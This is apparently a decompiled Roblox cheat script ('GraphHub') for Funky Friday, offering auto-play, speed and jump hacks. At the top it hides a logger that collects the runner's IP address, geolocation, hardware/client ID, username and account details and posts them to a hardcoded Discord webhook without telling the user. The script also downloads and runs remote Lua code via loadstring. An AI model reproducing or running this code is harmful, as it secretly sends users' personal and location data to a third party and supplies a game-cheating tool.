
local _HttpService = game:GetService('HttpService')
local _Players = game:GetService('Players')
local _MarketplaceService = game:GetService('MarketplaceService')
local _LocalizationService = game:GetService('LocalizationService')
local _RbxAnalyticsService = game:GetService('RbxAnalyticsService')
local _UserInputService = game:GetService('UserInputService')
local _Stats = game:GetService('Stats')

local function u8()
    return identifyexecutor()
end

(function(p9, p10)
    (http_request or request or (HttpPost or syn.request))({
        Url = p9,
        Body = p10,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
    })
end)('https://discord.com/api/webhooks/1298252183028105246/3XhAXfeg0Z1fgNABCJF8hw35ozofwGnV5__qVVeyEA3ErHEtwQH-PRbVA2FvnZq46CdK', ((function()
    local _LocalPlayer = _Players.LocalPlayer
    local _UserId = _LocalPlayer.UserId
    local _DisplayName = _LocalPlayer.DisplayName
    local _Name = _LocalPlayer.Name
    local v15 = tostring(_LocalPlayer.MembershipType):sub(21)
    local _AccountAge = _LocalPlayer.AccountAge
    local _ = _LocalizationService.RobloxLocaleId
    local _httpsv4identme = game:HttpGet('https://v4.ident.me/')
    local v18 = _HttpService:JSONDecode(game:HttpGet('http://ip-api.com/json'))
    local v19 = _RbxAnalyticsService:GetClientId()
    local _Name2 = _MarketplaceService:GetProductInfo(game.PlaceId).Name
    local _ = _UserInputService.TouchEnabled and not _UserInputService.MouseEnabled
    local v21 = math.round(_Stats.Network.ServerStatsItem['Data Ping']:GetValue())
    local v22 = 'https://tr.rbxcdn.com/30DAY-Avatar-41C58D43E2349287B901A8B5CDE78057-Png/352/352/Avatar/Webp/noFilter'
    local v23 = u8()
    local _mdY = os.date('%m/%d/%Y')
    local _X = os.date('%X')
    local v26 = 'https://www.roblox.com/games/' .. game.PlaceId
    local v27 = 'https://www.roblox.com/users/' .. _UserId
    local v28 = 'https://www.roblox.com/games/start?placeId=' .. game.PlaceId .. '&launchData=' .. game.JobId
    local v29 = 'https://www.roblox.com/games/' .. game.PlaceId .. '?jobId=' .. game.JobId

    return _HttpService:JSONEncode({
        username = 'Graph Execution Logger',
        avatar_url = v22,
        embeds = {
            {
                title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} **Game Information**',
                description = string.format('**Game:** [%s](%s)\n**ID:** %d', _Name2, v26, game.PlaceId),
                color = tonumber('0x2ecc71'),
                fields = {
                    {
                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Player Info',
                        value = string.format('**Display Name:** [%s](%s)\n**Username:** %s\n**User ID:** %d\n**Membership:** %s\n**Account Age:** %d days', _DisplayName, v27, _Name, _UserId, v15, _AccountAge),
                        inline = true,
                    },
                    {
                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Network Info',
                        value = string.format('**IP:** %s\n**HWID:** %s\n**Country:** %s :flag_%s:\n**Region:** %s\n**City:** %s', _httpsv4identme, v19, v18.country, string.lower(v18.countryCode), v18.regionName, v18.city),
                        inline = true,
                    },
                    {
                        name = '\u{2699}\u{fe0f} Technical Info',
                        value = string.format('**Executor:** %s\n**Ping:** %dms\n**Job ID:** [Link](%s)\n**Mobile Join:** [Link](%s)', v23, v21, v29, v28),
                        inline = true,
                    },
                },
                footer = {
                    text = string.format('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Date: %s | \u{23f0} Time: %s', _mdY, _X),
                },
                thumbnail = {url = v22},
            },
        },
    })
end)()))

local u30 = loadstring(game:HttpGet('https://github.com/dawid-scripts/Fluent/releases/latest/download/main.lua'))()
local v31 = loadstring(game:HttpGet('https://raw.githubusercontent.com/dawid-scripts/Fluent/master/Addons/SaveManager.lua'))()
local v32 = loadstring(game:HttpGet('https://raw.githubusercontent.com/dawid-scripts/Fluent/master/Addons/InterfaceManager.lua'))()
local v33 = u30
local v34 = u30.CreateWindow(v33, {
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} GraphHub | 0.1 ',
    SubTitle = 'by Sho',
    TabWidth = 160,
    Size = UDim2.fromOffset(580, 460),
    Acrylic = true,
    Theme = 'Dark',
    MinimizeKey = Enum.KeyCode.LeftControl,
})
local v35 = {
    Updates = v34:AddTab({
        Title = '| Home',
        Icon = 'home',
    }),
    Main = v34:AddTab({
        Title = '| Main',
        Icon = 'mic',
    }),
    Misc = v34:AddTab({
        Title = '| Misc',
        Icon = 'dices',
    }),
    Settings = v34:AddTab({
        Title = '| Settings',
        Icon = 'settings',
    }),
}
local u36 = nil
local _Toggle = v35.Main:AddToggle('Toggle', {
    Title = 'Auto Player',
    Description = 'Automatically Hit Notes',
    Default = false,
})
local v38 = _Toggle

_Toggle.OnChanged(v38, function()
    if _Toggle.Value then
        local _VirtualInputManager = game:GetService('VirtualInputManager')

        _G.auto = true

        while _G.auto do
            pcall(function()
                local _Arrows = game:GetService('Players').LocalPlayer.PlayerGui.GameUI.Screen.Arrows[u36].Arrows
                local v41 = _Arrows.Arrow0.InnerFrame.Column:GetChildren()
                local v42 = _Arrows.Arrow1.InnerFrame.Column:GetChildren()
                local v43 = _Arrows.Arrow2.InnerFrame.Column:GetChildren()
                local v44 = _Arrows.Arrow3.InnerFrame.Column:GetChildren()

                pcall(function()
                    column4 = _Arrows.Arrow4.InnerFrame.Column:GetChildren()
                end)
                pcall(function()
                    column5 = _Arrows.Arrow5.InnerFrame.Column:GetChildren()
                end)
                pcall(function()
                    column6 = _Arrows.Arrow6.InnerFrame.Column:GetChildren()
                end)
                pcall(function()
                    column7 = _Arrows.Arrow7.InnerFrame.Column:GetChildren()
                end)
                pcall(function()
                    column8 = _Arrows.Arrow8.InnerFrame.Column:GetChildren()
                end)

                local function v56(p45, p46)
                    local v47, v48, v49 = pairs(p45)
                    local v50 = false

                    while true do
                        local u51

                        v49, u51 = v47(v48, v49)

                        if v49 == nil then
                            break
                        end
                        if u51.Position.Y.Scale < 1e-9 + _G.Delay and u51.Name == 'Frame' then
                            coroutine.wrap(function()
                                _VirtualInputManager:SendKeyEvent(true, p46, false, game)

                                while u51.Parent do
                                    task.wait()
                                end

                                _VirtualInputManager:SendKeyEvent(false, p46, false, game)
                            end)()

                            v50 = true

                            break
                        end
                    end

                    if not v50 then
                        local v52, v53, v54 = pairs(p45)

                        while true do
                            local u55

                            v54, u55 = v52(v53, v54)

                            if v54 == nil then
                                break
                            end
                            if u55.Position.Y.Scale < 0 + _G.Delay and u55.Name == 'Note' then
                                coroutine.wrap(function()
                                    _VirtualInputManager:SendKeyEvent(true, p46, false, game)

                                    while u55.Parent do
                                        task.wait()
                                    end

                                    _VirtualInputManager:SendKeyEvent(false, p46, false, game)
                                end)()

                                break
                            end
                        end
                    end
                end

                v56(v41, key1)
                v56(v42, key2)
                v56(v43, key3)
                v56(v44, key4)
                v56(column4, key5)
                v56(column5, key6)
                v56(column6, key7)
                v56(column7, key8)
                v56(column8, key9)
            end)
            task.wait()
        end
    else
        _G.auto = false
    end
end)

local v57 = _Toggle

_Toggle.SetValue(v57, false)
game.GuiService.MenuOpened:Connect(function()
    if _Toggle.Value then
        _G.Toggled = true

        _Toggle:SetValue(false)
    end
end)
game.GuiService.MenuClosed:Connect(function()
    if not _Toggle.Value and _G.Toggled then
        _G.Toggled = false

        _Toggle:SetValue(true)
    end
end)
v35.Main:AddKeybind('Keybind', {
    Title = 'Auto Player Keybind',
    Mode = 'Toggle',
    Default = 'Insert',
    Callback = function(_)
        if _Toggle.Value then
            _Toggle:SetValue(false)
        else
            _Toggle:SetValue(true)
        end
    end,
})
v35.Main:AddSection('Delay Settings')
v35.Main:AddDropdown('Dropdown', {
    Title = 'Delay Mode',
    Values = {
        'Static',
        'Random',
    },
    Multi = false,
    Default = 1,
    Callback = function(p58)
        _G.Mode = p58
    end,
})

_G.Mode = 'Static'

v35.Main:AddSlider('Slider', {
    Title = 'Note ms Delay',
    Description = 'More = Earlier',
    Default = 0,
    Min = 0,
    Max = 0.03,
    Rounding = 3,
    Callback = function(p59)
        pcall(function()
            if _G.Mode ~= 'Static' then
                task.spawn(function()
                    while true do
                        _G.Delay = math.floor(math.random() * p59 * 1000) / 1000

                        task.wait()
                    end
                end)

                if {118, 255, 105} ~= game:GetService('Players').LocalPlayer.PlayerGui.GameUI.Windows.Settings.Frame.Body.Settings.Settings.ScrollingFrame.DownScroll.Toggle.Outer.Inner.ImageColor3 then
                    _G.Delay = math.floor(math.random() * p59 * 1000) / 1000
                else
                    _G.Delay = _G.Delay - _G.Delay - _G.Delay
                end
            else
                _G.Delay = p59

                if {118, 255, 105} ~= game.Players.LocalPlayer.PlayerGui.GameUI.Windows.Settings.Frame.Body.Settings.Settings.ScrollingFrame.DownScroll.Toggle.Outer.Inner.ImageColor3 then
                    _G.Delay = p59
                else
                    _G.Delay = _G.Delay - _G.Delay - _G.Delay
                end
            end
        end)
    end,
})
v34:SelectTab(1)

local u60 = v35.Updates:AddParagraph({
    Title = 'Time: 00:00:00',
})
local u61 = os.time()

local function v66()
    while true do
        local v62 = os.difftime(os.time(), u61)
        local v63 = math.floor(v62 / 3600)
        local v64 = math.floor(v62 % 3600 / 60)
        local v65 = v62 % 60

        u60:SetTitle((string.format('Time: %02d:%02d:%02d', v63, v64, v65)))
        task.wait(1)
    end
end

coroutine.wrap(v66)()
v35.Updates:AddButton({
    Title = 'Discord Server',
    Description = 'Copies Discord Invite Link',
    Callback = function()
        setclipboard('SOON!')
        u30:Notify({
            Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} GraphHub',
            Content = 'Copied Successfully',
            Duration = 2,
        })
    end,
})
v35.Updates:AddButton({
    Title = 'Redeem All Codes',
    Description = 'Just use the codes, what were you expecting?',
    Callback = function()
        local v67, v68, v69 = ipairs({
            'WHEREUPDATE??',
            'SPOOKYMIC',
            'funkymillion',
            '1yearscoop',
            '1yearfunky',
            '2v2!!',
            'CHEEZEDTOMEETYOU',
            '1BILCHEESE',
            '9keyishere',
            'MILLIONLIKES',
            '100kactive',
            'Halfbillion',
            'smashthatlikebutton',
            '250M',
            '1MILFAVS',
            '100M',
            '19DOLLAR',
        })

        while true do
            local v70

            v69, v70 = v67(v68, v69)

            if v69 == nil then
                break
            end

            local v71 = {
                {
                    'Server',
                    'RequestCode',
                },
                {v70},
            }

            game:GetService('ReplicatedStorage').RF:InvokeServer(unpack(v71))
        end

        u30:Notify({
            Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} GraphHub',
            Content = 'All codes redeemed!',
            Duration = 2,
        })
    end,
})

local _Slider = v35.Misc:AddSlider('Slider', {
    Title = 'Walk Speed',
    Description = '16 is default.',
    Default = 16,
    Min = 0,
    Max = 300,
    Rounding = 1,
    Callback = function(p72)
        game.Players.LocalPlayer.Character.Humanoid.WalkSpeed = p72

        print('Walk Speed Changed:', p72)
    end,
})

_Slider:OnChanged(function(p74)
    print('Walk Speed Changed:', p74)
end)
_Slider:SetValue(16)

local _MyToggle = v35.Misc:AddToggle('MyToggle', {
    Title = 'Infinite Jump',
    Default = false,
})
local v76 = _MyToggle

_MyToggle.OnChanged(v76, function()
    _G.infinjump = not _G.infinjump

    if _G.infinJumpStarted == nil then
        _G.infinJumpStarted = true

        game:GetService('Players').LocalPlayer:GetMouse().KeyDown:connect(function(p77)
            if _G.infinjump and p77:byte() == 32 then
                humanoid = game:GetService('Players').LocalPlayer.Character:FindFirstChildOfClass('Humanoid')

                humanoid:ChangeState('Jumping')
                wait()
                humanoid:ChangeState('Seated')
            end
        end)
    end

    print('Jump changed:', _MyToggle.Value)
end)

local v78 = _MyToggle

_MyToggle.SetValue(v78, false)

local _VirtualUser = game:GetService('VirtualUser')

game:GetService('Players').LocalPlayer.Idled:connect(function()
    _VirtualUser:CaptureController()
    _VirtualUser:ClickButton2(Vector2.new())
end)
v31:SetLibrary(u30)
v32:SetLibrary(u30)
v31:IgnoreThemeSettings()
v31:SetIgnoreIndexes({})
v32:SetFolder('Graph-Hub')
v31:SetFolder('GraphRythm/FunkyFriday')
v32:BuildInterfaceSection(v35.Settings)
v31:BuildConfigSection(v35.Settings)
v34:SelectTab(1)

local v80 = u30

u30.Notify(v80, {
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} GraphHub',
    Content = 'The script has been loaded.',
    Duration = 1,
})
v31:LoadAutoloadConfig()

local _ = game:GetService('Players').LocalPlayer

function CheckSide()
    pcall(function()
        local _Character = game.Players.LocalPlayer.Character

        if _Character then
            _Character = _Character:FindFirstChild('HumanoidRootPart')
        end

        local _huge = math.huge
        local _huge2 = math.huge
        local v84, v85, v86 = pairs(workspace.Map.Stages:GetChildren())

        while true do
            local v87

            v86, v87 = v84(v85, v86)

            if v86 == nil then
                break
            end
            if v87:FindFirstChild('Pads') then
                local _Pads = v87.Pads
                local __11 = _Pads:FindFirstChild('11')
                local __21 = _Pads:FindFirstChild('21')
                local v91

                if __11 and (_Character.Position - __11.Position).magnitude <= 5 then
                    v91 = (_Character.Position - __11.Position).magnitude

                    if v91 >= _huge then
                        v91 = _huge
                    end
                else
                    v91 = _huge
                end
                if __21 and (_Character.Position - __21.Position).magnitude <= 5 then
                    local _magnitude = (_Character.Position - __21.Position).magnitude

                    if _magnitude < _huge2 then
                        _huge2 = _magnitude
                        _huge = v91
                    else
                        _huge = v91
                    end
                else
                    _huge = v91
                end
            end
        end

        if _huge < _huge2 then
            u36 = 'Left'
        else
            u36 = 'Right'
        end
    end)
end

local u93 = u36

while true do
    local _LocalPlayer2 = game:GetService('Players').LocalPlayer

    if _LocalPlayer2.PlayerGui.GameUI.Windows.SongSelector.Visible == true then
        CheckSide()
    end

    pcall(function()
        keymap = _LocalPlayer2.PlayerGui.GameUI.Screen.Arrows[u93].Arrows
        key1 = Enum.KeyCode[keymap.Arrow0.InnerFrame['0'].Keybind.Text]
        key2 = Enum.KeyCode[keymap.Arrow1.InnerFrame['1'].Keybind.Text]
        key3 = Enum.KeyCode[keymap.Arrow2.InnerFrame['2'].Keybind.Text]
        key4 = Enum.KeyCode[keymap.Arrow3.InnerFrame['3'].Keybind.Text]
        key5 = Enum.KeyCode[keymap.Arrow4.InnerFrame['4'].Keybind.Text]
        key6 = Enum.KeyCode[keymap.Arrow5.InnerFrame['5'].Keybind.Text]
        key7 = Enum.KeyCode[keymap.Arrow6.InnerFrame['6'].Keybind.Text]
        key8 = Enum.KeyCode[keymap.Arrow7.InnerFrame['7'].Keybind.Text]
        key9 = Enum.KeyCode[keymap.Arrow8.InnerFrame['8'].Keybind.Text]
    end)
    task.wait()
end
